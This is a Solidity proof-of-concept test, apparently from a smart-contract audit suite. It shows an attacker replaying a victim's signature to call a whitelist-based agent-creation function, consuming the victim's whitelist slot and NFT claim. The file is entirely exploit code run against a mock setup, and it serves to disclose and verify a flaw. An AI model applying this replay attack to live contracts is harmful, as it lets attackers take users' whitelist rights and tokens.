// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_394_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);

        uint256 tokenId = 424242;
        nft.mint(victim, tokenId);

        bytes32 pid = keccak256("L02-whitelist-replay");
        string memory proposal = "base64proposal";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            pid, proposal, address(0), serverURL, tokenId, sig
        );

        assertTrue(requestID != bytes32(0), "agent not created");
        assertEq(uint256(blueprint.whitelistUsers(victim)), 2, "whitelist not consumed");
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "nft not marked pickup");
        assertEq(blueprint.getLatestUserProjectID(victim), pid, "project not attributed to victim");
    }
}
